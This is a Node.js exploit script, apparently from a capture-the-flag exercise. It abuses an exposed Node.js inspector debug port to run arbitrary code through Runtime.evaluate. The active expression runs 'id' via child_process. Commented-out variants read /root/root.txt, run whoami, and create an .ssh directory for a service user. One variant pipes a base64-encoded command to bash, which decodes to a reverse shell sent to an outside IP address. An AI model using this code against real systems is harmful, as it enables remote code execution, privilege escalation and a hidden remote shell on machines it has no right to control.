const WebSocket = require('ws');

const ws = new WebSocket('ws://127.0.0.1:9229/d42e9772-2b2d-45f9-a221-2d834654f5bd');

ws.on('open', () => {
  ws.send(JSON.stringify({
    id: 1,
    method: 'Runtime.evaluate',
    params: {
      //expression: "fetch('/root/root.txt').then(r => r.text())",
      //expression: "import('fs/promises').then(fs => fs.readFile('/root/root.txt', 'utf8'))",
      //expression: "process.binding('fs').readFileSync('/root/root.txt', 0, 0, false)",
      //expression: "module.constructor._load('child_process').execSync('whoami').toString()",
      //expression : "process.mainModule.require('child_process').execSync('mkdir /home/pipelinesvc/.ssh').toString()",
      //expression : "process.mainModule.require('child_process').execSync( 'echo bm9odXAgYmFzaCAtYyAnZXhlYyBiYXNoIC1pICY+L2Rldi90Y3AvMTkyLjE2OC4xNjkuMzEvNDQ0NiA8JjEnID4gL2Rldi9udWxsIDI+JiAm | base64 -d | bash').toString()",
      expression : "process.mainModule.require('child_process').execSync('id').toString()",
      awaitPromise: true 
    }
  }));
});

ws.on('message', (data) => console.log(data.toString()));
